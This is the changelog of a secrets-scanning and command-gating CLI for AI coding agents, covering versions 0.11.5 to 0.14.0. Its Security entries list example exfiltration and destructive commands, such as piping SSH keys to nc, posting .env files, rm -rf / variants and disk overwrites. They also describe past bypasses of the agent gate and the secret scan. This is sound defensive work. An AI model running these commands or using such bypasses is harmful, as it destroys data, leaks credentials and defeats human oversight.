# Changelog

All notable changes to this project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.0.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

### Security

- Google auth keys (`AQ.Ab8RN6…`, the only kind AI Studio has issued since May 28, 2026) are detected by the built-in patterns, in Node, Python and the VS Code extension. An auth key with no key-like name beside it, as in a chat message or a trace, scanned clean.

## [0.14.0] - 2026-12-31

### Upgrading

- Run `rafter agent install-hook` again, and `rafter agent install-hook --push` if you use the pre-push hook. An older hook keeps working but does not have the changes below.
- `rafter secrets --range` finds more than before: keys added and removed again inside the range, and keys in commit and tag messages. A CI job that uses it can fail where it passed.
- `rafter agent init` exits 1 when it left a config file as it was. It used to exit 0.

### Added

- Limits on remote scans, all off by default: `scan.cooldown` (least time between two scans of a repository, such as `24h` or `7d`), `scan.monthly_cap` (at most this many scans a month) and `scan.require_approval` (every scan needs a person's yes). Set them with `rafter agent config set scan.cooldown 24h` or in `.rafter.yml`; the stricter value counts. They cover `rafter run`, `rafter scan`, `rafter sites create`, `rafter sites scan` and the MCP site tools. A scan that a limit stops is not requested; the command exits 7 and names the limit, when the next scan is allowed and how to read the last result. See "Limits on remote scans" in `shared-docs/CLI_SPEC.md`. Both Node and Python.
- `--override-limit "<who allowed it and why>"` starts one scan past the limits, for use with a person's permission. It prints a warning, and the scan starts only once the override is in the audit log. With the rafter hook installed, an agent's command with this flag needs approval: Claude Code asks you first. At a terminal, rafter asks instead. When a limit is set, `rafter usage` shows how many scans passed one this month. Both Node and Python.
- GitHub Action (`github-action/`): `scan.monthly_cap` and `scan.require_approval` in a checked-out `.rafter.yml` count there too, and the new `override-limit` input starts the scan anyway.

### Changed

- `rafter agent config set` on `scan.plus_requires_approval` is blocked for agents, like the settings for the hooks and the command policy. Both Node and Python.
- `rafter agent install-hook` stores how to start rafter in the git hooks, so they also work where git runs with a short `PATH`. The hooks now say why they block: a secret, a scan that did not finish, or a rafter that could not start. A stored rafter that starts and then fails blocks the commit. Both Node and Python.
- `rafter agent install-hook` works from a linked worktree, and says so when `core.hooksPath` keeps the hook from running, or when the hook will not run the stored Node or Python because others can change the file. Both Node and Python.
- `rafter secrets --range` scans the lines each commit in the range adds, not the difference between its two ends, and names the commit in each finding (`commit` in JSON). New `--range-exclude` leaves out commits reachable from a revision or ref prefix. `--diff` is unchanged. Commits a remote's default branch already has are left out, apart from what differs between the two ends, and the output says how many. In a shallow clone, where the result cannot be exact, it warns and says to fetch the full history. Both Node and Python.
- `rafter secrets --range`, `--history`, the pre-push hook and the PreToolUse hook's push scan also read the lines a merge commit adds by itself, and commit and annotated tag messages. Both Node and Python.
- `rafter secrets` says how many findings `scan.exclude_paths` hides, also in JSON under `_suppressed`, names the file each hidden finding's rule comes from, and warns when that file is not committed. `--baseline` says how many findings the baseline hides. Both Node and Python.
- An unknown key in any section or list entry of `.rafter.yml` now gets a warning on stderr, with a suggestion when a known key is close or belongs in another section: `Unknown policy key "scan.exclude_path" — the rafter CLI ignores it. Did you mean "scan.exclude_paths"?`. Only unknown top-level and `docs` keys were reported before. Each policy warning prints once per run, and the agent hooks leave unknown keys out. Results and exit codes are the same. Both Node and Python.
- GitHub Action (`github-action/`): the log and the PR comment say which findings `severity-threshold` does not check: those with an unknown or missing severity, and with `severity-threshold: critical` those rated `error`, which count as high. The job's result does not change. The README explains how severities are counted.

### Security

- `rafter secrets` and the hooks tell betterleaks never to check a found secret with the service that issued it (`--validation=false`). betterleaks 1.1.2 and later can do that. It was already off in every release rafter works with; now a changed default in betterleaks cannot turn it on. Both Node and Python.
- The git pre-push hook scans the commits being pushed, whatever is checked out, and works in a bare repository. On a push to a URL it does not scan again what a remote with that URL already has. Both Node and Python.
- The PreToolUse hook scans what a command could commit before it runs: the files it stages itself, or every change it could commit when the hook cannot fully read the command, and also the text of the command and the file `git commit -F` names. A refusal then says how to pass. Both Node and Python.
- The PreToolUse hook answers within 5 seconds on any input: what it could not check in time needs approval. Both Node and Python.
- Scans of git changes read more files and lines as text. They read file paths the same way whatever `diff.noprefix` or `diff.mnemonicPrefix` say, and names with accents, quotes or tabs as they are, so exclusions match them. Both Node and Python.
- The agent hooks read UTF-8 input with a byte order mark, and the Python CLI reads UTF-8 whatever the system's encoding.
- The command classifier reads more spellings of `eval`, `source` and shells. Both Node and Python.

### Fixed

- MCP server: an argument that is missing or has no clear meaning gets a tool error that names it, for every tool and with the same text in Node and Python. In Node, a wrong type, a path that does not exist or an unset config key ended in an internal error, and `"false"` was read as true. The common forms that clients send, such as `"5"` for a number, `"yes"` for a boolean or a JSON text for a list, work in both.
- MCP `read_audit_log` reads a `since` time without a zone as UTC in both. Node read it as local time, so away from UTC it left out entries or added some.
- MCP `suppress_finding` no longer hides every rule under the path when `rules` is an empty list, or in Node a text. Leave `rules` out to cover every rule. Both Node and Python.
- Python MCP server: every request read before the input closes gets its answer. Requests sent through a pipe lost the last ones, with exit code 0. After 180 seconds without an answer the server reports what is left and exits 1. It keeps answering `ping` during a long scan.
- `rafter run --skip-interactive` prints the scan ID on stdout, as `{"scan_id": "..."}` with `--format json`, also with `--quiet`. Stdout was empty, so the documented way to fetch the result later did not work. Both Node and Python.
- Python: `rafter run` accepts any 2xx answer to a new scan, as Node does.
- Before rafter changes or deletes a file of yours, it keeps a copy in `~/.rafter/backups/` (the last 10 per file, always including the newest write) and says where. This includes a `.bak` file that `--force` replaces, and your global git config before `install-hook --global` sets `core.hooksPath`. Both Node and Python.
- Changes to your files are written to a temporary file and renamed into place, keeping the file's mode and any symlink to it. Both Node and Python.
- A file that cannot be read, is not UTF-8, holds a value of an unexpected type or a number that would change on rewrite, is read-only, or is a symlink leading out of its project is left as it is and named. This covers a section of `~/.rafter/config.json`, and an `.aider.conf.yml` that `agent disable aider.read` cannot parse. Both Node and Python.
- `rafter agent init`, `disable` and uninstall take out only rafter's own hooks. They keep your other hooks in the same group, and a command of yours that wraps or chains rafter's hook. A settings file in which nothing changes is not written again. Removing the old Aider lines changes no other value. Both Node and Python.
- `rafter agent status` in the Node CLI sees the Claude Code hooks that `init` wrote. It said "not installed", because they hold a full path.
- Python: `rafter agent enable` and `disable` of `cursor.hooks` handle all three Cursor events that `init` adds, not only one.
- `rafter agent install-hook --global` keeps a hook you edited, as the per-repository install does. Both Node and Python.
- `rafter agent init` exits 1 and names what is not installed when it left a config file as it was. Both Node and Python.
- YAML configs (`.aider.conf.yml`, `~/.hermes/config.yaml`) are edited line by line, so comments, anchors and order stay. Where that is not possible the file is left as it is and the lines to add are printed. Both Node and Python.
- The `suppress_finding` tool keeps the comments in `.rafter.yml`, and says why when it cannot change the file. Both Node and Python.
- JSON config, pattern, baseline and piped input files may start with a byte order mark. Both Node and Python.
- Python: files, git output and the output of other tools are read and written as UTF-8, whatever the system's encoding.
- Python: a policy, ignore or pattern file may start with a byte order mark, and one with a byte that is not UTF-8 is still applied, with a warning.
- Python: JSON and YAML configs are written with their letters as they are, and a JSON config keeps its byte order mark and line endings.
- GitHub Action (`github-action/`): an empty report, or a reply that is not one JSON document, is `status: unreadable` and fails the job with any jq version. A scan that fails before its report is read has `status: failed` and gives the reason.
- GitHub Action (`github-action/`): text from the server takes one line in the job log, without control characters, and a `%` in it shows as sent.
- GitHub Action (`github-action/`): a report whose `status` is something other than `completed` is `status: unreadable` and fails the job, and the message names it. A report with no `status` is still counted.
- GitHub Action (`github-action/`): the PR comment needs no checkout, fits GitHub's length limit and says when the report is cut. Earlier comments are deleted only after the new one is posted, on every page of a long conversation, and only when the action wrote them. The report is now the last part of the comment.
- `rafter gates` maps Java files with long whitespace lines in seconds. Both Node and Python.
- Rating a very long command takes time in proportion to its length. Some long commands took time that grew with the square of their length, so the hook could run out of time and refuse a harmless command. Both Node and Python.
- The PreToolUse hook reads a long command that could commit in time linear in its length. Both Node and Python.
- A hand-written `~/.rafter/config.json` may hold any subset of the settings. In the Node CLI, one with part of `agent.commandPolicy` made the PreToolUse hook deny every command (`policy.blockedPatterns is not iterable`), and one without `agent.audit` wrote no audit log. Python stopped on a section of the wrong type. Now a missing or `null` value gets its default, and a value of the wrong type gets its default and a warning, the same in both CLIs.
- Loading `~/.rafter/config.json` never writes it, and `rafter agent config set` changes only the value it is given: values this version does not know or cannot use stay in the file. A file that is not valid UTF-8 or JSON is refused with exit code 2, where `set` used to replace it with the defaults. Both Node and Python.
- Python: one byte that is not UTF-8, or one custom pattern that does not compile, no longer stops the CLI from reading the rest of the config. `config get` and `config set` work for `agent.skills` and every `agent.environments` entry.
- `rafter agent disable` exits 1 when it cannot record the component as disabled, and `rafter agent init` ends with a warning that names the config file when it cannot record what it installed. Both Node and Python.
- `rafter agent config set agent.commandPolicy.<key>` also writes the default block and approval lists when the section is new, because earlier Node releases need them. Both Node and Python.
- Python: with stderr closed, messages no longer go to stdout.
- Python: `rafter` no longer stops with an encoding error on Windows when its output goes to a file or a pipe.

## [0.13.1] - 2026-12-24

### Changed

- **GitHub Action (`github-action/`): a partial scan no longer passes a gating job quietly.** With `severity-threshold` set, a scan that did not finish now gets an error annotation and a line in the PR comment. The check still passes in this release; **a later release will fail it**. Choose now with the new `allow-partial` input: `false` fails incomplete scans today, `true` accepts them. The new `partial` output is `true` for such a scan. `rafter run` is unchanged.
- The docs and skills now say what a remote scan keeps: the clone is deleted when the scan ends, and the report keeps code snippets.

### Security

- Redact credentials in remote URLs in error output. Both Node and Python.
- The command classifier reads encoded text in nested shell commands. Both Node and Python.

### Fixed

- For a git remote on a self-hosted server, `rafter run` no longer suggests `--repo`, which would have scanned github.com. It points to `rafter secrets .`, which scans the files locally.
- `rafter ci init` generates a pipeline that runs as written. GitLab and CircleCI never read the files it wrote, the CircleCI install failed with `EACCES`, both used a Node the CLI no longer supports, GitHub workflows never ran on `master`, fork pull requests failed for lack of a key, and GitLab scanned each merge request push twice.
- `rafter run` in CI scans what the job is building. GitHub pull requests submitted the merge ref, GitLab merge request and tag pipelines failed on a detached HEAD, GitLab subgroup paths were cut short, gitea.com was not recognized, and Gitea Actions jobs were submitted as GitHub repositories.
- `rafter run` exits `1` when no result came back, where an unknown status or a maintenance page exited `0`.
- The GitHub Action says why a scan did not run or failed, flags partial scans, and no longer fails a job because it could not post a PR comment.
- The read-only API key error links to `https://rafter.so/account`.
- `rafter agent config set scan.plus_requires_approval true` now turns on the approval gate for paid Plus scans. The Node CLI stored the key where nothing read it and the Python CLI dropped every spelling, so both reported success and then submitted the scan. A global config that already has the key at the top level is honored. (sable-gju8)
- `rafter agent config set` rejects a key that does not exist or a value of the wrong type, with exit code 2, instead of reporting success. Keys may be spelled in camelCase or snake_case in both CLIs. (sable-57es)
- Python: `rafter agent config set agent.commandPolicy.<key>` keeps the rest of the section, and `config get` reads camelCase keys.
- A grep pattern ending in `$` no longer makes a command high risk when the rest of the line only uses simple tools such as `ls`, `wc`, `sort` and `head`. Next to any other command it is still flagged. `grep 'done$' notes.txt; ls` was rated high and the Claude Code hook denied it, because the closing quote was read as the start of ANSI-C quoting. This also tightens detection of encoded commands. An approval message names the check that fired instead of `Rule: policy match`. Both Node and Python. (#405)

## [0.13.0] - 2026-12-22

### Added

- **Datadog API and application keys are detected** (#23, #358). The pattern is anchored on Datadog context (`DD_API_KEY`, `DD_APP_KEY`, `DATADOG_API_KEY`, the `DD-API-KEY` header and similar), so a bare 32-character hex string such as an MD5 hash does not match. Both Node and Python. Thanks to @daocuong11 for the contribution.

### Changed

- **In Claude Code, the pretool hook asks before an approval-tier command instead of refusing it.** `rm -rf dist`, a force push or `npm publish` used to be denied outright, so the person could not approve it inline. The hook now answers `"ask"`, which Claude Code shows as its permission prompt and denies in a `-p` run with no one to answer. Hard blocks (critical commands, deny-list matches, staged secrets) are still denied, and other platforms, including Codex and Continue, which share the output format, still get deny. Both Node and Python. (sable-g73z)

### Security

- **Command-gate rules hold for other spellings of the same command.** `dd … of=/dev/nvme0n1` (and `vd*`, `xvd*`, `mmcblk*`, `disk*`, either operand order), `> /dev/nvme0n1` and a fork bomb with spaces are critical, not low. `chmod -R 777`, `chmod --recursive 777`, `chmod 0777` and `chmod a+rwx`/`o+rwx` are high, like `chmod 777`. `curl`/`wget` piped into `python3`, `perl`, `node`, `ruby` or `php` is high, like a pipe into a shell; `| python3 -m json.tool` stays low. `kill -KILL`, `-s KILL`, `--signal=KILL` and `-SIGKILL` are medium, like `kill -9`. The `curl`/`wget`-into-shell rules no longer scale quadratically: a 400 KB command classified in 18 s and now in under 0.5 s. Both Node and Python. (sable-mktm)
- **The pretool hook scans staged files for any command that runs `git commit` or `git push`, not only one that starts with it.** `cd repo && git commit`, `git -C . push`, `FOO=1 git push`, `true; git commit` and `/usr/bin/git commit` used to commit a staged secret unscanned. `git commit-graph` is no longer mistaken for a commit. Both Node and Python. (sable-5nv3)
- **A betterleaks run that leaves no usable report is a failed scan, not a clean one.** An empty, unparseable, non-array or missing report used to count as zero findings, so `--engine betterleaks` exited 0 with `degraded: false`. The scan now falls back to the patterns engine and the JSON carries `degraded: true` with the reason, as it already did for a crash or timeout. A clean betterleaks report (`null` or `[]`) is unchanged. Both Node and Python. (sable-pg5b)
- **Sending a secret off the machine, and catastrophic infrastructure deletes, now need approval.** `cat ~/.ssh/id_rsa | nc …`, `env | curl -d @- …`, `curl -F f=@~/.aws/credentials …`, `scp ~/.aws/credentials host:`, `wget --post-file=.env …` and similar rated low and ran unprompted; so did `terraform destroy`, `kubectl delete namespace`, `kubectl delete … --all`, `aws s3 rb`, `aws s3 rm --recursive`, `gcloud projects delete` and `az group delete`. They are now `high`. A secret source alone, a network command alone, public keys, `.env.example` and single-resource deletes such as `kubectl delete pod` stay low. Both Node and Python. (sable-07ld)
- **The PostToolUse hook's secret redaction now reaches the model in Claude Code.** It wrote the redacted output to `modifiedToolResult`, a field Claude Code does not read, and scanned only `output`, `content` and `error`, so a secret printed to Bash stdout or returned by Read was shown unredacted. The hook now writes `updatedToolOutput`, redacts every string in the response while keeping its shape (Claude Code ignores a replacement that does not match the tool's schema), and adds a note to the model. Both Node and Python. Checked against the published hooks reference and the hook's own output; not yet confirmed in a live Claude Code session. (sable-qp1g)
- **The command gate hard-blocks `rm -rf /` however the path ends.** `rm -rf /;`, `rm -rf /&&…`, `rm -rf /|…`, `rm -rf /&`, `(rm -rf /)` and the same on `/etc`, `/home` and the other critical directories rated `high`, a tier policy can opt out of, instead of `critical`. Both Node and Python. (sable-5adm)
- The PreToolUse hook now scans Claude Code's `NotebookEdit` cells and every `mcp__*` tool's input for secrets, and `agent init --with-claude-code` registers matchers for them. A secret written to a notebook, or sent out through an MCP tool such as a GitHub file push or a Slack message, was not scanned. Rerun `rafter agent init --with-claude-code` to pick up the new matchers.
- On `git push`, the PreToolUse hook now also scans the commits not yet on any remote, not only the staged files. A secret committed earlier was pushed unscanned.
- The PreToolUse hook's commit and push scans now run in the repo the command runs git in: after `cd dir &&`, under `git -C dir`, with `--git-dir`/`--work-tree`, and in the agent's working directory when the platform sends one. `git -C ../other push` scanned the hook's own directory and let a secret in `../other` go out. A `cd` the hook cannot resolve, such as `cd "$DIR"`, leaves the scan where it was.
- The hook's staged-diff scan, `rafter secrets --staged`, `--diff` and `--range`, and the secret scan in `rafter agent exec "git commit ..."` no longer run a repo's `diff.external` or textconv drivers. Either could replace the diff the scan reads, so `git config diff.external true` hid a staged secret, and `diff.external` ran a command. Both Node and Python. (sable-jkdh, sable-5p3z)
- A secret added to a renamed file, or to a symlink replaced by a regular file, is now caught by `rafter secrets --staged`, `--diff` and `--range`, the pre-commit hook, the PreToolUse hook and `rafter agent exec`. Every one of them skipped those files, so renaming a file while adding a key committed it unscanned. Both Node and Python. (sable-2tpo)
- Hardened the PreToolUse hook's protection of Rafter's own security settings. Both Node and Python. (sable-g896)

### Fixed

- The command hook stays fast on commands with many lines. Both Node and Python.
- **A very long command no longer stalls the pretool hook.** The interceptor sanitized the command once per policy pattern, and configs saved by older releases kept the slow `curl`/`wget`-into-shell patterns; both are fixed, and saved configs are migrated on load. A 400 KB command took over 40 s in the hook; it now takes about 2 s in Node and 5 s in Python. (sable-9zw1)
- **`mkfs`, `fdisk` and `parted` are hard-blocked only when run, not when named.** As bare substrings they made `vim departed.md`, `man parted`, `pytest tests/test_fdisk.py` and `npm i parted-utils` unconditional blocks no policy could lift. Real invocations stay critical, including through `sudo`, `sh -c`, `timeout`, `xargs`, a subshell, an absolute path or a `VAR=value` prefix. Both Node and Python. (sable-7dfe)
- **Node: `rafter policy export --output` writes the file instead of crashing** with `require is not defined`; Python was unaffected. (sable-ttaa)
- **Node: a `.rafter.yml` `docs` entry with a `url` and no `id` no longer discards the whole policy file.** The same ESM `require` bug made the loader drop risk level, ignore rules and command policy with only a stderr warning; the entry now gets the id `sha256(url)[:8]`, as in Python. (sable-ttaa)
- **Windows installs made by the Python CLI through 0.11.x upgrade cleanly.** Those files were written with CRLF line endings, so `agent update` and the pretool auto-update read every untouched skill and rule as edited, kept it and left a `.rafter-new` beside it. A file that differs from a shipped version only by CRLF line endings now counts as rafter's own. Both Node and Python. (sable-atp9)
- `rafter agent exec` runs a command you approve. In the Node CLI, answering `yes` or `y` at the approval prompt cancelled the command and logged it as blocked (#397). In the Python CLI, ending input at the prompt (Ctrl-D) aborted without logging the denial; it now cancels and logs it as blocked. In the Node CLI, ending input at any other yes/no prompt now answers no instead of quitting with no message.
- **The hook command `agent init` and `agent update` write runs when a path has a space.** On Windows, Node's default `C:\Program Files\nodejs\node.exe` was written unquoted, so `sh -c` split it, exited 127 and left the gate inert. Paths are now quoted for `sh` where needed, with forward slashes on Windows, in Claude Code, Codex, Gemini and Cursor hooks. In Node, if the new command still cannot be found by `sh` (exit 127), the existing rafter hook entry is kept and the install warns, and an install run where `sh` is not on PATH reports the hook as untested instead of inert. Python's `agent verify` and `agent status` now recognize the absolute hook command, and re-running init replaces an old Windows-form entry instead of adding a second one. Both Node and Python. Thanks to @acknex2 for the report and the repro. (#389)

## [0.12.0] - 2026-11-15

### Added

- **`rafter gates [path]` maps a codebase's security gates for an audit.** It lists the functions whose names say they decide whether something is allowed (authorize, authenticate, `can*`, `is*Allowed`, `check*`, `verify*`, middleware and similar), ranked by name and path, and groups gates that implement the same contract (sync and async variants, two backends, v1 and v2), flagging a group when one member lacks a guard call (escaping, path normalization or containment, constant-time compare, expiry, limits) that another makes. Go, Python, JavaScript, TypeScript, Java and Ruby; test, vendored and generated code is skipped and `.gitignore` is honored. Static and offline, with text output sized for an agent and `--json`. The `rafter-code-review` skill's audit path now starts with it. Both Node and Python, with identical output, including for Unicode text (a BOM, non-breaking spaces, emoji). A hostile tree cannot stall it: very long lines, unclosed quotes and files of thousands of unclosed definitions map in seconds. It warns on stderr when no file was scanned.
- **`rafter secrets` and `scan local` take several paths** (`rafter secrets a.py b.py infra/c.tf`) and merge them into one report with the same JSON shape. Before, Node scanned only the first path and Python failed with `No such command 'b.py'`. Both Node and Python.
- **`-a` / `--agent` works after a subcommand** (`rafter secrets . -a`); both runtimes rejected it as an unknown option. `agent audit` and `skill review`, which have their own `--agent <value>` filter, keep it; `rafter -a <cmd>` still works there. Both Node and Python.
- **`--out <file>` on `secrets` and `scan local`** writes the JSON or SARIF payload to a file, for agents whose sandbox blocks shell redirection. Both Node and Python.
- **`rafter counters show` and `rafter counters clear`: local-only usage counters.** rafter now counts unknown commands and flags, exit codes per command, hook decisions per risk tier, scan engines, fall-backs and durations, and crash error classes in `~/.rafter/usage/` (kept 7 days). Keys come from a fixed allowlist (`shared-docs/usage-counters.json`) and never carry paths, repo names, command lines, secrets or error messages. An unknown command or flag is kept only when it is close to one of rafter's own names or built from their words; anything else, such as a project name, is recorded as `other`. Local-only: nothing is sent anywhere, and there is no network code. `counters show` adds the CLI version, runtime, OS and skill staleness, and `--json` gives a stable object to paste into an issue. Off with `agent.usage.enabled: false` in `~/.rafter/config.json` (a project `.rafter.yml` cannot set it), `RAFTER_USAGE_COUNTERS=0` or `DO_NOT_TRACK=1`. Both Node and Python.
- **`rafter agent update` refreshes every installed integration after a CLI upgrade.** It finds the platforms rafter is installed for, from the install record or, for older installs, from rafter's own files, and re-applies their skills, rules, sub-agents, instruction blocks, hooks and MCP entries, as `agent init` does, without adding any platform you did not install or changing your risk level. Edited files are kept as with `init`. Supports `--dry-run`, `--force`, `--quiet` and `--local`. Both Node and Python.
- **The pretool hook brings installed skills and rules up to date after a CLI upgrade.** Once a day, if the install is older than the CLI, it replaces skill, rule and sub-agent files that still hold rafter's own content (proved by hash), keeps any you edited with the new version beside them as `<file>.rafter-new`, and prints one line to stderr. It never writes to stdout or changes a hook decision, and does not touch hooks, MCP entries or instruction blocks (run `rafter agent update` for those). `RAFTER_DISABLE_AUTO_UPDATE=1` turns it off. Both Node and Python.
- **Edited files waiting on a new version are flagged until you reconcile them.** `agent init`, `agent update`, `agent status` and `agent verify` list each kept file with a one-line instruction: merge your changes into `<file>.rafter-new`, move it over `<file>`, then run `rafter agent update` (or delete `<file>.rafter-new` to keep yours). The next update reports the file `reconciled` once and then leaves it alone until a release changes it again. `status --json` and `verify --json` gain `needs_reconcile`. Both Node and Python.
- **`rafter agent status` and `rafter agent verify` say when installed integrations are out of date** and name `rafter agent update`; their `--json` output gains `stale` and `installed_version`. An out-of-date install does not change `verify`'s exit code. Both Node and Python.
- **JSON output reference** (#36, #357). `shared-docs/JSON_SCHEMAS.md` records the observed JSON output of the local commands, hooks and MCP tools in both runtimes, with field tables; `CLI_SPEC.md` stays the canonical contract. Thanks to @bbdevelops for the contribution.

### Changed

- **The instruction block `rafter agent init` writes into CLAUDE.md, AGENTS.md and GEMINI.md is shorter and no longer asks for `rafter run` before "done".** That step scans the pushed commit and needs an API key, so on local work agents could not do it and skipped the review with it. The block (about 2,180 to 1,080 characters) says which code needs a review, points each stage at one skill, and describes `rafter secrets` and `rafter run` by what they cover. The `rafter-code-review` skill now says a review is finished when every gate on the worklist has a verdict, not at the first finding, and that "matches upstream" is not a verdict. The Cursor, Windsurf and Continue code-review rules say the same. Rerun `rafter agent init` to update an installed block. Both Node and Python.
- **The `rafter-code-review` skill now fires on security audits, not only on diffs.** Its description names codebase audits and finding vulnerabilities, and is shorter. Its audit path starts with a security-gate checklist: inventory the functions that decide whether something is allowed, then try to make each say yes wrongly (loose matching, fail-open logic, missing validity checks, security values set but never read, a twin implementation that lost its guard, containment, escaping and limits).
- **A clean text result from `rafter secrets` says it covers secrets only**, not a code security review. JSON output is unchanged. Both Node and Python.
- **Node: `--staged`, `--diff` and `--range` outside a git repo** print `Error: Not in a git repository`, as Python does, instead of git's raw error.
- **`rafter agent init` reports what it did to each installed file.** Every skill file (including `docs/`), per-skill rule file and sub-agent file gets one line: `added`, `updated`, `kept` or `replaced`; files already up to date are summed into one `N files unchanged` line. `--dry-run` shows the same predicted outcome per file. Lines that need attention (`kept`, `replaced`) still print, to stderr, under `--quiet`. Both Node and Python.
- **Repository layout.** The shared test battery and corpus files moved from the repo root to `fixtures/battery/`, `demo.gif` and `demo.tape` moved into `demo/`, and internal drafts and a bead-store export were removed from the tree. No change to the published packages.
- **`rafter run`, `rafter get` and `rafter usage` print errors through the shared formatter** (#34, #341): `[ERROR] <message>` with `-a`, `✗ <message>` otherwise, and HTTP failures read `HTTP <status> — <detail>` with the detail flattened to one line and capped at 200 characters. A 429 on submit now prints `Quota exhausted` in quiet mode too, in both runtimes. Exit codes are unchanged. Both Node and Python. Thanks to @jing2003 for the contribution.
- **Python: `typer` is capped below 0.30.** The CLI adjusts the Click tree typer builds (to accept `-a` after a subcommand), which relies on typer internals; 0.29 changed one and crashed every command, so the range is pinned to versions the suite has run against (#361).

### Fixed

- **Agent-facing docs and rules no longer point at commands and skills that do not exist.** `rafter brief commands` printed headings left over from old skill layouts; it now prints the skill's Fast Path and the Quick Decision Table from the CLI reference. The Cursor, Windsurf and Continue rules for `rafter-secure-design`, `rafter-code-review` and `rafter-skill-review` were rewritten to name real `rafter` commands, and they say the full skill directory installs only for Claude Code (`.claude/skills/`) and for Codex and Gemini (`.agents/skills/`). Aider has no skill loader, so `RAFTER.md` now carries a short note naming the terminal commands to run instead; `agent init --with-aider` and `agent enable aider.read` both write it, and `agent disable aider.read` removes it with the main block, deleting `RAFTER.md` when nothing else is left and keeping any user text. Installing skills now also removes a rafter-published skill directory left behind by a rename (identified by `publisher: rafter-security` in its `SKILL.md`; a user's skill with the same name is left alone, and a symlinked one is unlinked, never followed). Both Node and Python.
- **Re-running `rafter agent init` or `rafter agent enable` no longer overwrites skill, rule or sub-agent files you edited.** A file that still holds content rafter installed is updated as before; a file you changed is left alone, and the new version is written beside it as `<file>.rafter-new`. `rafter agent init --force` replaces such a file and saves the old one as `<file>.bak`. Rafter records what it installed in `~/.rafter/installed.json` (`./.rafter/installed.json` with `--local`), and recognizes files from earlier releases by their content. Both Node and Python.
- **Retired skills and rules are removed only when they are unmodified rafter files.** A renamed skill directory or rule file left over from an earlier release is deleted only if it carries rafter's publisher tag or matches content rafter shipped; otherwise it is kept and reported. Both Node and Python.
- **Re-running `rafter agent init --with-openclaw` now updates the OpenClaw skill.** It used to skip the skill whenever one was already installed, so an upgraded CLI never replaced it. The skill now follows the same policy as every other platform: updated when it holds rafter's content, kept (with `SKILL.md.rafter-new` beside it) when you edited it, and reported per file. `rafter agent update` refreshes it too. The legacy `~/.openclaw/skills/rafter-security.md` from rafter ≤ 0.7.7 is removed only when it matches content rafter shipped. Both Node and Python.
- **`rafter agent enable openclaw.skills` installs the skill where OpenClaw reads it**, `~/.openclaw/workspace/skills/rafter-security/SKILL.md`, instead of the legacy `~/.openclaw/skills/rafter-security.md`. Both Node and Python.
- **Installing Cursor support no longer deletes text you wrote in the legacy `.cursor/rules/rafter-security.mdc`.** `agent init --with-cursor` and `agent enable cursor.instructions` deleted the whole file; they now remove only rafter's marked block and delete the file only when nothing else is left. In Python, `cursor.instructions` now manages the per-skill rules and sub-agent that `agent init` writes, as in Node, instead of the retired consolidated file. Both Node and Python.
- **The Cursor sub-agent written by the Python CLI no longer has a stray blank line in its frontmatter**, so it now matches the file the Node CLI writes. Python only.
- **`CLI_SPEC.md` names the vulnerability field `severity`**, not `level`, matching the wire format (#357).

## [0.11.7] - 2026-11-02

### Security

- **The command gate no longer allows `rm -rf /` spelled with abbreviated flags, an escaped command name, or `find`.** GNU rm accepts any unambiguous prefix of a long option, so `rm --recur --forc /` deleted with no prompt: it rated low, and `rafter agent exec` ran it. A long rm flag, abbreviated or not, now rates the same as its short form (`--recursive` as `-r`, `--force` as `-f`), so `rm --recur --forc ./build` needs approval like `rm -rf ./build`, and an ambiguous prefix such as `--ver` is ignored as rm ignores it. `r\m -rf /` is read as `rm` (the shell drops the backslash). `find / -delete` and `find /etc -exec rm {} \;` are hard-blocked like `rm -rf` on that path, while `find` below a critical root (`find . -name '*.pyc' -delete`) keeps its tier. `rm -rf /*` and `rm -rf -- /` are hard-blocked like `rm -rf /` (they needed approval). GNU rm also reads flags placed after its operands, so `rm / -rf` and `rm /etc -rf` rated low; rm's flags now count wherever they appear up to a `--` (after which `-rf` is a file name, so `rm -- -rf` stays low), and `rm ./build -f` needs approval like `rm -f ./build`. `find ~ -delete` and `find $HOME -delete` need approval like `rm -rf ~` (they rated low). (sable-e7ju) Both Node and Python.

### Fixed

- **MCP `scan_secrets` with engine `auto` or `betterleaks` no longer crashes once betterleaks reports a finding** (sable-p8lb). `union_scan_results()` and the MCP handler's read-error filter both read `.read_error` on every engine's result, but `BetterleaksScanResult` never had that field, so either engine path raised `AttributeError: 'BetterleaksScanResult' object has no attribute 'read_error'` as soon as betterleaks found anything — the Python CLI's own scan commands were unaffected because they convert betterleaks results before union, and Node was unaffected because reading an absent property there just yields `undefined`. `BetterleaksScanResult` now carries an optional `read_error: str | None = None` field, matching Node's optional `readError?`. Python only.

## [0.11.6] - 2026-11-01

### Fixed

- **`rafter skill review --help` crashed with `rich.errors.MarkupError` instead of printing usage** (sable-it5s). Its argument help text named the `github:owner/repo[/subpath]` and `npm:pkg[@version]` shorthand forms with literal square brackets, which Rich's console markup reads as style tags; the unmatched `[/subpath]` raised rather than rendered. Brackets are now escaped so the literal text shows, and the same bug is fixed where it silently swallowed text instead of crashing: `rafter agent scan --help` and `rafter agent audit-skill --help` now show their `[deprecated...]` notices instead of dropping them. A new smoke test runs `--help` through every command and subcommand in the CLI tree. Python only.
- **`.rafter.yml` keys spelled in camelCase now take effect in the CLI.** The configuration reference shows camelCase keys such as `scan.excludePaths`, and the hosted scanner reads them, but both CLIs read only snake_case and silently ignored the rest, so a path excluded with `scan.excludePaths` was still scanned. Every multi-word key (`riskLevel`; `commandPolicy` and its `blockedPatterns`, `requireApproval` and `allowedPatterns`; `excludePaths` and `customPatterns` at the top level and under `scan`; `scan.autoUpdateBetterleaks`; `scan.plusRequiresApproval`; `audit.retentionDays`, `audit.logLevel` and `audit.logPath`; `cache.ttlSeconds` on a `docs` entry) now accepts either spelling. When a mapping carries both, snake_case wins, as on the hosted scanner. Both Node and Python.
- **CLI_SPEC states the exit code of a bare 429 while polling: `1`** (sable-1jx5). The polling table called a bare 429 "quota exhausted" but gave no exit code, so it read as exit `3`, which `rafter run`/`rafter get` return only for a 429 on scan submit. Both runtimes already exit `1`; this is a docs fix.

## [0.11.5] - 2026-10-30

### Security

